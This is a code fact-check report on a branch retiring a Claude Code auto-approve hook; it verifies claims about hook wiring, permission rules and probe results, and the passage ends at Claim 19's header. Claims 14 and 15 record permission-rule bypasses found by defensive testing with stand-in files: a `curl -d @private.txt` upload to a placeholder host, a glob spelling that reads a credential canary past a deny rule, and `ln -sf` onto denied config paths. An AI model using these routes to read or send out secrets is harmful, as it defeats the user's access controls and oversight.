# Code Fact-Check Report

Commit: 5e089c4a

**Commit:** 5e089c4a
**Replication:** k=3

**Repository:** /workspace/.worktrees/wt-2026-12-24-retire-auto-approve-hook (branch chore/retire-auto-approve-hook)
**Scope:** `git diff main...HEAD` without docs/reviews/, plus the messages of the branch commits
**Checked:** 2026-12-24
**Total claims checked:** 27 (merged; r1 checked 23, r2 23, r3 20)
**Summary:** 24 verified, 2 mostly accurate, 0 stale, 0 incorrect, 1 unverifiable

Each claim carries the text of the replicate whose verdict won. `S/`, `R/` and similar paths in it are that replicate's scratch directory; the replicate reports beside this file give their provenance.

---

## Claim 1a: "elan is fetched from its GitHub release at a pinned version, like git-delta above, and verified against per-arch SHA-256 digests pinned as build ARGs", and the `shfmt` layer is gone with nothing referring to it

**Location:** `devcontainer-config/Dockerfile:421-423`
**Type:** Configuration / Staleness
**Verdict:** Verified
**Confidence:** High
**Verification mode:** static
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers the elan comment against its own layer, and the absence of any `shfmt` or `SHFMT_` reference under `devcontainer-config/`; does not establish that the image builds, nor what the elan release page publishes.

The layer checks what the comment says: `ARG ELAN_SHA256_AMD64=42b94d42…`, `ARG ELAN_SHA256_ARM64=05febd12…` and `echo "${ELAN_SHA}  elan.tar.gz" | sha256sum -c - && \` (`devcontainer-config/Dockerfile:429-430,442`; excerpt, the enclosing RUN continues to `elan --version` — read). `rg -i 'shfmt|SHFMT' devcontainer-config` finds nothing (paraphrased — no quote available because the claim covers absence of matches).

**Evidence:** `devcontainer-config/Dockerfile:421`: "# elan is fetched from its GitHub release at a pinned version, like git-delta"; `devcontainer-config/Dockerfile:428-448`

**Replicate verdicts:** r1=Verified · r2=Verified · r3=Verified
**Replicate annotations:** r2: "Covers the elan layer, the git-delta comparison and leftover references to the removed layer; does not establish that the image builds (not built)." · r3: "Covers the comment's references and that nothing left names the removed layer or its variables; does not establish that the image builds (not built here)."

---

## Claim 1b: "the release publishes no checksum asset to `sha256sum -c` against"

**Location:** `devcontainer-config/Dockerfile:422-423`
**Type:** Reference
**Verdict:** Unverifiable
**Confidence:** Low
**Verification mode:** static
**Scope:** Covers only whether this can be confirmed here; does not suggest that it is false.
**Legibility-target:** for-author

It is a fact about the elan v4.2.4 release page, which needs the network. The branch reworded the sentence and did not add the claim. Repository records agree with it: Q-012 collected the digests by hashing the downloads, `curl -sL "https://github.com/leanprover/elan/releases/download/$V/elan-$t.tar.gz" | sha256sum` (`docs/working/questions-archive.md:841`).

**Evidence:** `docs/working/questions-archive.md:827-845`

**Replicate verdicts:** r1=Verified (compound) · r2=Unverifiable · r3=Unverifiable
**Replicate annotations:** r1: "Covers the elan comment against its own layer, and the absence of any `shfmt` or `SHFMT_` reference under `devcontainer-config/`; does not establish that the image builds, nor what the elan release page publishes." · r3: "Covers nothing about elan's release page; does not establish that the statement is wrong. The branch only rewords it."

---

## Claim 2: "since FP-161's fix (2026-09-12) the merge matches our hook groups by where they live, which is why this removal reaches old settings by itself"; "deep equality" and "strands the old entry" are history

**Location:** `docs/decisions/023-wire-hooks-from-the-image.md:176-182`
**Type:** Behavioral / Reference
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers hook groups, the fix's date and the amendment's list of what is history; does not say that permission rules are matched by value still, and an old entry in a mixed group, or under another path, does stay (Claim 12).

The fix is 95f5a86d, dated 2026-09-12, "make the wiring merge replace our stale groups". The program selects by location: `| all((.command // "")` / `| contains($dir + "/hooks/")))` (`hooks/lib/wiring-merge.jq:43-44`, excerpt; the enclosing reduce was read whole). With deep-equality subtraction put back, the retirement case and the stale-group case both fail.

Command: `bash G/mutants.sh`; cwd `G/new`; exit 0; 2026-12-24T21:55:53Z to 21:57:43Z.

**Evidence:** `docs/decisions/023-wire-hooks-from-the-image.md:181`: "`wiring.json` strands the old entry\": since FP-161's fix (2026-09-12) the merge matches our"; `docs/failure-patterns.md:304`; `G/logs/mutants.txt`

**Replicate verdicts:** r1=Verified · r2=Verified · r3=Verified
**Replicate annotations:** r2: "Covers hook groups, the fix's date and that both phrases stand in the older text; does not cover permission rules, which are still matched by text (claim 7)." · r3: "Covers the date, the mechanism, and that "deep equality" and the "strands the old entry" consequence are both in the record above; does not establish the result in a real container after the release."

---

## Claim 3: Row 97's figures: "8 of 65,154 shell commands, and all 8 run without it; of 600 real commands replayed … it saved none. It took 0.1 to 0.2 s … about 1,800 lines"

**Location:** `docs/decisions/log.md:120`
**Type:** Reference
**Verdict:** Verified
**Confidence:** High
**Verification mode:** static
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers agreement with the cited research and the line count; does not re-derive the transcript counts or the replay, whose scripts were not kept.

The research says "It approved 8 of 65,154 commands" and "Replayed with no hook and the same rules, all 8 run" (`docs/working/research-2026-12-23-auto-approve-widening.md:65`), "0 of 600 replayed with this project's rules" and "0.16 s as installed, 0.23 s as on main" (`:98`). The performance review it cites has 163 ms and 229 ms for a 268 KB record (`docs/reviews/performance-review-2026-12-22-auto-approve-narrowing.md:34`). The two deleted files hold 1,073 and 759 lines, 1,832 in all, by `git diff --numstat`.

**Evidence:** `docs/working/research-2026-12-23-auto-approve-widening.md:65`, `docs/working/research-2026-12-23-auto-approve-widening.md:98`

**Replicate verdicts:** r1=Verified · r2=Verified · r3=Verified
**Replicate annotations:** r2: "Covers agreement with the cited research and git history; does not re-measure the transcript counts or the 600-command replay, whose scripts were not kept." · r3: "Covers agreement with the cited research, the line counts, and that no remaining hook emits "allow"; does not establish the 30-day transcript counts afresh (checked against the research only)."

---

## Claim 4: Row 97: "the image's `shfmt` layer, which nothing else in this repo used. No hook approves a command any more"

**Location:** `docs/decisions/log.md:120`
**Type:** Architectural
**Verdict:** Verified
**Confidence:** High
**Verification mode:** static
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers tracked files and the eight wired hooks; does not cover other repositories, or a user's own hooks, that may call `shfmt`.

At 105c7dc8, `git grep -il shfmt` outside records and run data lists only `README.md`, the Dockerfile, decision 023, the decision log and the hook (paraphrased — no quote available because the claim covers absence of matches). In `hooks/`, the string `"allow"` survives only in a comment: `# "deny" wins over any auto-approve hook's "allow" (deny > ... > allow).` (`hooks/guard-trusted-writes.py:719`).

**Evidence:** `hooks/guard-trusted-writes.py:719`, `hooks/wiring.json:54-129`

**Replicate verdicts:** r1=Verified · r2=Verified · r3=Verified (compound)
**Replicate annotations:** r2: "Covers this repo's hooks and tracked files; does not cover hooks from plugins or a user's own settings." · r3: "Covers agreement with the cited research, the line counts, and that no remaining hook emits "allow"; does not establish the 30-day transcript counts afresh (checked against the research only)."

---

## Claim 5: Row 97 retires rows 53 and 64, ends row 23's wiring, and says "The hook was added in July because Claude Code could not match piped and compound commands"; "the hook copies that version's rule matching"; "could only answer \"allow\" or nothing"

**Location:** `docs/decisions/log.md:120`
**Type:** Reference / Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** static
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers the rows named, the date, the stated purpose and the allow-only role; does not establish what a future revert would approve.

The hook was added by 6818d351 on 2026-07-09. Its header read "Claude Code's prefix matching doesn't handle pipes - this hook fixes that." and "The hook emits one decision, "allow", or nothing" (105c7dc8:`hooks/auto-approve-allowed-commands.sh:3,54-55`). Rows 23, 53 and 64 are the wiring, the accepted gaps and the shape allowlist.

**Evidence:** `docs/decisions/log.md:46`, `docs/decisions/log.md:76`, `docs/decisions/log.md:87`

**Replicate verdicts:** r1=Verified · r2=— · r3=— · single-replicate detection
**Replicate annotations:** none

---

## Claim 6: The corpus table: 6 / 128 / 71 / 16 / 0 / 2 of 223 distinct calls, 15 records left out

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:27-38`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers the recorded corpus in default mode on 2.1.358, user-tier rules, fake API; does not establish behaviour of commands outside the corpus, of `auto` mode or of other versions.

I ran the whole of `rerun.sh.txt` again, with a checkout of 105c7dc8 and the harness extracted as the doc's Gotchas describe. Every count and all listed rows match `rerun.out.txt`, including `not RAN with the hook, RAN without it: 0`. The listed RAN → PROMPTED rows number 16. The earlier run's plan reads "distinct cmds: 168 skipped: 15", as the text says.

Command: `timeout 1500 bash ./rerun.sh G/old G/rr/res`; cwd `G/rr`; it ran to its final `workdir` line, and as a background job its exit code was not recorded; started 2026-12-24T21:55:52Z.

**Evidence:** `runs/retire-auto-approve-hook-2026-12-24/rerun.out.txt:4-31`; `G/logs/rerun.txt`; `runs/probe-rerun-2-1-354-2026-12-22/results/retest/corpus-plan.txt`

**Replicate verdicts:** r1=Verified · r2=Verified · r3=Verified
**Replicate annotations:** r2: "Covers the recorded corpus in default mode, headless, on 2.1.358; does not prove the result for commands outside the corpus." · r3: "Covers the whole table on Claude Code 2.1.358 in default mode; does not establish behaviour in `auto` mode or for commands outside the corpus."

---

## Claim 7a: "`rerun.out.txt` lists the 16. They include …"; "`ls /tmp` … and `cd sub && git log` ask, while `cd ./sub && ls` runs"

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:38`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers these commands on 2.1.358 in default mode; does not cover `cd sub && ls`, which is claim 17b.
**Legibility-target:** for-author

The six examples are all in the recorded list of 16. P3 gave the same verdicts for `ls /tmp`, `cd sub && git log` and `cd ./sub && ls` under every rule set tried.

**Evidence:** `runs/retire-auto-approve-hook-2026-12-24/rerun.out.txt`, `S/cdsub.out.txt`, `S/cdsub2.out.txt`

**Replicate verdicts:** r1=Verified (compound) · r2=Verified · r3=Verified
**Replicate annotations:** r1: "Covers these four commands on 2.1.358 in default mode with allow rules for every part, with and without deny rules; does not establish why Claude Code differs, or behaviour on other versions." · r3: "Covers these four commands on 2.1.358 with every part allowed and `sub` present; does not establish a rule for which commands ask."

---

## Claim 7b: "every part allowed: `ls /tmp`, `cd sub && ls` and `cd sub && git log` ask, while `cd ./sub && ls` runs"

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:38`
**Type:** Behavioral
**Verdict:** Mostly accurate
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-author
**Scope:** Covers these four commands on 2.1.358 in default mode with allow rules for every part, with and without deny rules; does not establish why Claude Code differs, or behaviour on other versions.

Three of the four hold in every setup tried. `cd sub && ls` asks only when the settings also hold a `Read(...)` deny rule. With the parts allowed and no such rule it runs. It also ran in 24 further sessions with no deny rule at all (user and project tier, folder present and absent, five allow lists and an empty one), and with only an `Edit(...)` deny, a `Bash(...)` deny or an ask rule:

```text
== nodeny
RAN       hook=- | 'cd sub && ls' | QPP-RAN
RAN       hook=- | 'cd ./sub && ls' | QPP-RAN
PROMPTED  hook=- | 'cd sub && git log' | QPP-PROMPTED
PROMPTED  hook=- | 'ls /tmp' | QPP-PROMPTED
== readdeny
PROMPTED  hook=- | 'cd sub && ls' | QPP-PROMPTED
RAN       hook=- | 'cd ./sub && ls' | QPP-RAN
```

(excerpt of `G/logs/cdprobe2.txt`; the rest read.) `hooks/wiring.json` ships three `Read(...)` denies, so in a container or host set up from this repo the sentence is right as written. The missing qualifier matters to someone who tries to repeat the probe with allow rules alone. A precise version adds: "with a `Read(...)` deny rule in force, as `hooks/wiring.json` ships". The next section's "commands like those above ask again" (`:44`) inherits the same condition for this one command. The guide does not list `cd sub && ls`, so it is unaffected.

Commands: `bash cdprobe.sh` (finished 2026-12-24T21:59:55Z, exit 0) and `bash cdprobe2.sh` (finished 2026-12-24T22:00:18Z, exit 0); cwd `G`.

**Evidence:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:38`: "The review's live probes on the same version found more, every part allowed: `ls /tmp`, `cd sub && ls` and `cd sub && git log` ask, while `cd ./sub && ls` runs."; `G/logs/cdprobe.txt`, `G/logs/cdprobe2.txt`, `G/logs/probes.txt`

**Replicate verdicts:** r1=Mostly accurate · r2=Mostly accurate · r3=Verified (compound)
**Replicate annotations:** r2: "Covers `cd sub && ls` on 2.1.358, headless, default mode; does not establish which kinds of `Read(...)` rule matter beyond the two sets tried, or why." · r3: "Covers these four commands on 2.1.358 with every part allowed and `sub` present; does not establish a rule for which commands ask."

---

## Claim 8: "129 pairs over seven probes. 53 go from running to asking, 0 the other way. That run used the hook from before its narrowing"

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:40`
**Type:** Behavioral / Reference
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers a recount of the stored file; does not re-run those probes on 2.1.354.

Recount: 8 + 1 + 1 + 9 + 40 + 35 + 35 = 129 pairs; 53 RAN/PROMPTED, 28 RAN/RAN, 9 PROMPTED/PROMPTED, 39 DENIED/DENIED, nothing else. That run's research doc speaks of the narrowing as still to land: "When `fix/auto-approve-narrowing` lands, about 50 of those rows should move" (`docs/working/research-2026-12-22-probe-rerun-2-1-354.md:193`).

Command: `python3 G/recount.py`; cwd the session's worktree; exit 0; 2026-12-24T22:04:46Z.

**Evidence:** `runs/probe-rerun-2-1-354-2026-12-22/expected/retest-verdicts.tsv:1-564`; `G/logs/recount.txt`

**Replicate verdicts:** r1=Verified · r2=Verified · r3=Verified
**Replicate annotations:** r2: "Covers a recount of the stored file; does not re-run those probes." · r3: "Covers the stored file's counts; does not re-measure those probes on 2.1.354."

---

## Claim 9: "What exists", "Invariants" and "Design choices": file sizes, wiring group, merge behaviour, `shfmt`'s one user, `UserPromptSubmit` as "the one group left with two hooks", P5 on `Read()`

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:12-21`, `docs/working/research-2026-12-24-retire-auto-approve-hook.md:46-52`
**Type:** Architectural / Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers each stated fact; does not judge the choices.

`jq` over the wiring gives eight hooks and one event, `["UserPromptSubmit"]`, with a group of more than one. P5's stored rows show both sides of `Read()`: `cat private.txt` DENIED and `cat < private.txt` DENIED. The guard file is not in the diff (paraphrased — no quote available because the claim covers absence from `git diff --stat`).

Command: `bash G/mutants.sh`, last section; cwd `G/new`; exit 0; 2026-12-24T21:57:43Z or shortly after.

**Evidence:** `hooks/wiring.json:55-68`; `G/logs/mutants.txt`; `runs/probe-rerun-2-1-354-2026-12-22/expected/retest-verdicts.tsv`

**Replicate verdicts:** r1=Verified · r2=— · r3=Verified
**Replicate annotations:** r3: "Covers the merge rule, the guard comment left alone, the `UserPromptSubmit` choice and the group's old contents; does not establish that every possible user hook group survives (a group that runs only files under our `hooks/` is taken as ours)."

---

## Claim 10: The nine pre-mortem rows

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:58-68`
**Type:** Behavioral / Error-handling
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers the mechanisms named in rows 1 to 4, 6, 8 and 9; does not establish how the interactive screen displays the error line (row 3), that the image builds (row 6 says so itself), or rows 5 and 7, which are judgments.

- Row 1: the re-run corpus has 0 calls that start running (Claim 6).
- Row 2: with the gate unwired, test 10 fails.
- Row 3: a wired missing file gives `finished with status 127` and `Hook PreToolUse:Bash (PreToolUse) error: status code 127` for each shell command; the allowed `ls` still ran and the unlisted `touch y` still asked.
- Row 4: with the rule dropped from the wiring, test 15 fails.
- Row 6: see Claim 1.
- Row 8: an entry under a former config dir survives the merge; the old hook with no `shfmt` on PATH prints a parse error to stderr, nothing to stdout, and exits 0.
- Row 9: row 97 says "first re-run its tests and trust probes on the Claude Code version then installed".

Commands: `bash G/mutants.sh` (cwd `G/new`), `bash G/more.sh` (cwd `/tmp`, 2026-12-24T21:58:44Z), `bash G/dbg.sh` (cwd `G/pp/h`, 2026-12-24T22:00:59Z); each exit 0.

**Evidence:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:62`; `G/logs/mutants.txt`, `G/logs/more.txt`, `G/logs/dbg.txt`

**Replicate verdicts:** r1=Verified · r2=Verified · r3=Verified
**Replicate annotations:** r2: "Covers each row's factual statement about code or records; does not cover its predictions about people (row 5) or that the image builds (row 6 says it was not built)." · r3: "Covers each row's stated mechanism; does not establish that the image builds (row 6 says it was not built) or how the interactive screen shows the error line in row 3."

---

## Claim 11a: Plan, size, test table and "For the dev cycle", with its check command

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:87-118`
**Type:** Behavioral / Reference
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers the size, the two failing cases with the old wiring, the check command before the release, and the references; does not establish the `0` after the release, or what the next image build installs.

- Size: 192 changed lines outside the two deleted files, plus 1,832.
- With 105c7dc8's `hooks/wiring.json`, tests 7 and 10 fail and no other shown case does.
- The check command on this container's settings prints `1`, exit 0. On a hook with no `command` it prints `0`; the form before ba461461 failed there with exit 5.
- `install.sh`'s by-name program, run on old and new merged settings, prints one line: `UNWIRE hook: "PreToolUse [Bash] bash /home/u/cfg/hooks/auto-approve-allowed-commands.sh"`.
- The Claude Code layer sits below the cut: `RUN : "$CLAUDE_CODE_REFRESH" && npm install -g @anthropic-ai/claude-code@${CLAUDE_CODE_VERSION}` (`devcontainer-config/Dockerfile:380`), with `ARG CLAUDE_CODE_VERSION=latest` (`:19`), and the mod check runs after it (`:524`, `:531`).
- Q-475 [1]'s quoted words are at `docs/working/questions-archive.md:18377`. Q-492 names the two trust probes (`docs/working/watching.md:353`). The three ideas are at `docs/roadmap.md:110`, `:352` and `:356`. The digest prints each log row that mentions revisiting (`scripts/dev-cycle.sh:331`). No brief of 2026-12-20 or later mentions #39344.

Commands: `bash G/mutants.sh` (cwd `G/new`), `bash G/more.sh` (cwd `/tmp`), `bash G/last.sh` (cwd `G`, 2026-12-24T22:00:49Z); each exit 0.

**Evidence:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:105`; `G/logs/mutants.txt`, `G/logs/more.txt`, `G/logs/last.txt`

**Replicate verdicts:** r1=Verified · r2=Verified · r3=Verified
**Replicate annotations:** r2: "Covers the stated numbers, quotes and commands; does not judge whether Q-475's wording amounts to a waiver." · r3: "Covers the sizes, the re-run recipe and the two failing cases; does not judge whether Q-475 waives the size cap."

---

## Claim 11b: "For the dev cycle": the check command prints 1 before the release and 0 after; the cache, Q-492, roadmap, row 53 and #39344 bullets

**Location:** `docs/working/research-2026-12-24-retire-auto-approve-hook.md:100-118`
**Type:** Behavioral / Reference
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Scope:** Covers the command on this container's settings and on merged copies, and each cited entry; does not cover the released image.
**Legibility-target:** for-orchestrator-synthesis

- The command prints `1` on this container's settings today, and `0` after the new merge, also beside a hook with no `command` field (T3).
- `CLAUDE_CODE_VERSION` is `latest` (`devcontainer-config/devcontainer.json:29`), its install sits below the removed layer (`devcontainer-config/Dockerfile:380`), and the mod check runs at `:524` and `:531`.
- Q-492 asks for `trust-matrix.sh.txt` and `live-check.sh.txt` (`docs/working/watching.md:353`). The three roadmap ideas are at `docs/roadmap.md:110`, `:352` and `:356`.
- Row 53 holds "Revisit if the hook is ever relied on", which the digest greps for (`scripts/dev-cycle.sh:394`).
- #39344 stands as fact at `hooks/guard-trusted-writes.py:757`, `test/hooks/guard-trusted-writes.bats:16` and `test/link-claude-home-wiring.bats:282`. The guard build's brief does not mention it.

**Evidence:** `S/t3.out.txt`, `docs/working/watching.md:353`, `docs/roadmap.md:110`, `scripts/dev-cycle.sh:394`, `devcontainer-config/Dockerfile:380`

**Replicate verdicts:** r1=Verified (compound) · r2=Verified · r3=Verified
**Replicate annotations:** r1: "Covers the size, the two failing cases with the old wiring, the check command before the release, and the references; does not establish the `0` after the release, or what the next image build installs." · r3: "Covers the command before the release and on a hook with no command, and each pointer; does not establish the `0` after the release, which needs the new image."

---

## Claim 12: "`install.sh` unwires it (its review shows an `UNWIRE hook:` line). An old entry can stay if the merge did not run, if it shares a group with a hook of your own, or if it names another config dir or spells the path differently"

**Location:** `guides/bare-host-hook-wiring.md:225-227`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers the merge program and the review's by-name list; does not run `install.sh` end to end.

An entry alone in its group goes. The same entry beside a user's hook, under `/old/cfg/hooks/`, or written `$HOME/cfg/hooks/…` stays in each case. The UNWIRE line is quoted in Claim 11. `install.sh` runs the same program: `-f "${new}hooks/lib/wiring-merge.jq" "$s_view" > "$snew") \` (`devcontainer-config/install.sh:1058`, excerpt; the block to `:1093` was read).

Commands: `bash G/mutants.sh` (cwd `G/new`) and `bash G/last.sh` (cwd `G`); each exit 0; 2026-12-24T21:57Z and 22:00Z.

**Evidence:** `G/logs/mutants.txt`, `G/logs/last.txt`, `hooks/lib/wiring-merge.jq:38-48`

**Replicate verdicts:** r1=Verified · r2=Verified · r3=Verified (compound)
**Replicate annotations:** r2: "Covers the by-name program, each listed reason, and that a missing hook file does not block; does not cover a full `install.sh` run or how the error looks on the interactive screen (the headless output showed none)." · r3: "Covers the three examples, each listed reason and the missing-file effect; does not establish that the examples are all the commands that ask, or how the error looks on the interactive screen."

---

## Claim 13: "with the file gone it shows a non-blocking error on each shell command, and with an old copy of the file still there it goes on approving"

**Location:** `guides/bare-host-hook-wiring.md:227-229`
**Type:** Error-handling
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers both states on 2.1.358 in a headless run, `shfmt` present for the second; does not establish how the interactive screen shows the error, and in an image without `shfmt` an old copy approves nothing (Claim 10, row 8).

Missing file: status 127 and one error logged for each of the two shell commands, and neither was blocked. Old file present: all eleven probe commands ran, including four that asked without it (`ls /tmp`, `cd /tmp; ls`, `cd sub && git log`, `cd /tmp && git log`).

Commands: `bash G/dbg.sh` (cwd `G/pp/h`, 2026-12-24T22:00:59Z), `bash G/probes.sh` (cwd `G`, finished 2026-12-24T21:59:04Z); each exit 0.

**Evidence:** `G/logs/dbg.txt`, `G/logs/probes.txt`

**Replicate verdicts:** r1=Verified · r2=Verified (compound) · r3=Verified (compound)
**Replicate annotations:** r2: "Covers the by-name program, each listed reason, and that a missing hook file does not block; does not cover a full `install.sh` run or how the error looks on the interactive screen (the headless output showed none)." · r3: "Covers the three examples, each listed reason and the missing-file effect; does not establish that the examples are all the commands that ask, or how the error looks on the interactive screen."

---

## Claim 14: "The `Read(...)` rule stops only some shell reads (`cat`, not `curl -d @FILE`). Claude Code applies the deny even after a hook `allow` (host test Q-082) … a spelling without the literal name … gets past it"

**Location:** `guides/bare-host-hook-wiring.md:212-216`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers stand-in files and rules of the same shape on 2.1.358; does not touch the real login file, and does not list every read that `Read()` misses.

With `curl` and `cat` allowed and `Read(private.txt)` denied: `cat private.txt` DENIED, `curl -d @private.txt https://example.invalid` RAN. With `Bash(*.qcred-canary*)` denied under a hook that always allows: `curl -d @$HOME/x/.qcred-canary …` DENIED, `cat ~/x/.q*` RAN. Q-082 is at `docs/working/questions-archive.md:2042`.

Commands: `bash G/probes.sh`, `bash G/last.sh`; cwd `G`; each exit 0; 2026-12-24T21:59:04Z and 22:00:49Z.

**Evidence:** `G/logs/probes.txt`, `G/logs/last.txt`

**Replicate verdicts:** r1=Verified · r2=Verified · r3=Verified
**Replicate annotations:** r2: "Covers an allow-listed `ln` with an `Edit` deny, and the guard outside a web-tainted session; does not cover other writers." · r3: "Covers stand-in files under the same rule shapes on 2.1.358; does not list every shell read a `Read(...)` rule stops, and the real login file was not used."

---

## Claim 15: "where an allow rule covers `ln`, `ln -sf` onto a denied path runs (Claude Code 2.1.354), and the guard does not catch it"

**Location:** `guides/bare-host-hook-wiring.md:217-218`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers `~` and `$HOME` spellings of the target; does not cover `${HOME}` or other variables, which asked in the stored verdicts.

The stored 2.1.354 rows have `ln -sf a.txt ~/.qpp/target.json` RAN with no hook, and it ran again on 2.1.358 while the `cp` control was DENIED. Fed `ln -sf` commands onto the config dir's settings and instruction file, HEAD's guard prints nothing; the `cp` control prints `"permissionDecision": "deny"`.

Commands: `bash G/probes.sh` (cwd `G`), `bash G/mutants.sh` (cwd `G/new`); each exit 0; 2026-12-24T21:59:04Z and 21:57Z.

**Evidence:** `runs/probe-rerun-2-1-354-2026-12-22/expected/retest-verdicts.tsv`; `G/logs/probes.txt`, `G/logs/mutants.txt`

**Replicate verdicts:** r1=Verified · r2=Verified (compound) · r3=Verified
**Replicate annotations:** r2: "Covers an allow-listed `ln` with an `Edit` deny, and the guard outside a web-tainted session; does not cover other writers." · r3: "Covers literal, `~` and `$HOME` targets in the stored 2.1.354 verdicts and the guard on a literal settings path; does not cover spellings such as `${HOME}`, which prompt."

---

## Claim 16: "Claude Code now matches piped and compound commands against your allow rules itself … In other modes some commands it approved ask again although your rules allow every part, such as `cd DIR && git log`, or `ls /tmp` and `cd /tmp; ls` (a path outside the project)"

**Location:** `guides/bare-host-hook-wiring.md:219-224`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers the three examples and simple pipes and `&&` lists in default mode on 2.1.358; does not test `acceptEdits` or `plan` mode, and the 8 commands in `auto` mode rest on the cited research.

Without the hook, `ls | cat` and `ls && ls -la` ran, and `ls /tmp`, `cd /tmp; ls`, `cd sub && git log`, `cd ./sub && git log` and `cd /tmp && git log` asked. With the hook all of them ran. The examples do not depend on a deny rule, unlike the one in Claim 7.

Command: `bash G/probes.sh`; cwd `G`; exit 0; finished 2026-12-24T21:59:04Z.

**Evidence:** `G/logs/probes.txt`, `G/logs/cdprobe2.txt`

**Replicate verdicts:** r1=Verified · r2=Verified · r3=Verified
**Replicate annotations:** r2: "Covers the three named commands in default mode and the two command forms the 8 took; does not replay the 8 originals or cover other permission modes." · r3: "Covers the three examples, each listed reason and the missing-file effect; does not establish that the examples are all the commands that ask, or how the error looks on the interactive screen."

---

## Claim 17: "a group that runs only files under the config dir's hooks/ is replaced, so an edited or removed hook leaves an already-merged settings.json at the next run. Permission rules are matched by their text, so one edited or removed below stays there until pruned by hand"

**Location:** `hooks/wiring.json:25-30`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers groups under an event the wiring still has ("for each event below") and rules the wiring no longer carries; does not cover an event dropped from the wiring, whose groups stay, or the two legacy rule forms the program prunes itself, which its header describes.

The idempotence case, the stale-group case and the retirement case pass at HEAD (18 of 18 in the file). For rules the program subtracts the current list only: `(((.permissions[$mode] // []) - $wiring.permissions[$mode]` (`hooks/lib/wiring-merge.jq:60`, excerpt; the enclosing reduce continues to the end of the file — read).

Command: `bash G/mutants.sh`; cwd `G/new`; exit 0; 2026-12-24T21:55:53Z.

**Evidence:** `hooks/lib/wiring-merge.jq:32-69`; `G/logs/mutants.txt`

**Replicate verdicts:** r1=Verified · r2=Verified · r3=Verified
**Replicate annotations:** r2: "Covers events the wiring still carries, reruns, and a removed permission rule; does not cover an event the wiring drops altogether (the text limits itself to "each event below") or the legacy spellings the merge also prunes, for which the text points to the merge program." · r3: "Covers replacement, idempotence and a stale rule that stays; does not restate the exceptions (legacy single-slash and `Write` forms are pruned), which the comment leaves to `wiring-merge.jq`."

---

## Claim 18: "Every hook here is non-blocking EXCEPT guard-trusted-writes.py … and live-verify-gate.sh"

**Location:** `hooks/wiring.json:32-37`
**Type:** Behavioral
**Verdict:** Verified
**Confidence:** High
**Verification mode:** static
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers whether a hook can stop a tool call or prompt; does not mean the others never exit 2: `claude-config-audit.sh` does, after the edit has happened.

The gate ends in `exit 2` (`hooks/live-verify-gate.sh:253`) and the guard emits `"deny"`. The auditor is `PostToolUse` and says "The edit itself has already happened; nothing is blocked" (`hooks/claude-config-audit.sh:16`). The two reminders and two usage loggers end in `exit 0`, and `web-taint-mark.py` in `sys.exit(0)`. Decision 023 names the opt-out: "**`CC_SKIP_HOOK_WIRING=1`** skips the merge entirely." (`docs/decisions/023-wire-hooks-from-the-image.md:45`).

**Evidence:** `hooks/live-verify-gate.sh:253`, `hooks/claude-config-audit.sh:121`, `hooks/log-usage.sh:91`, `hooks/log-usage-post.sh:72`, `hooks/dd-routing-reminder.sh:56`, `hooks/batch-feedback-routing-reminder.sh:98`

**Replicate verdicts:** r1=Verified · r2=Verified · r3=Verified
**Replicate annotations:** r2: "Covers whether a wired hook can stop a tool call; does not cover the correctness of what the two hooks block." · r3: "Covers all eight wired hooks' exits and decisions; does not cover an interpreter crash."

---

## Claim 19: "Claude Code issue #39344 reported that a hook 'ask' overrides permissions.deny (it did not in headless runs on 2.1.347 to 2.1.354, but the guard still defers)"

**Location:** `hooks/wiring.json:39-44`
**Type:** Behavioral / Reference
**Verdict:** Verified
**Confidence:** High
**Verification mode:** executed
**Legibility-target:** for-orchestrator-synthesis
**Scope:** Covers headless runs on the three versions measured in that range (2.1.347, 2.1.348, 2.1.354) and 2.1.358; does not cover the versions between them, the interactive screen, or the issue's text, which was not fetched.

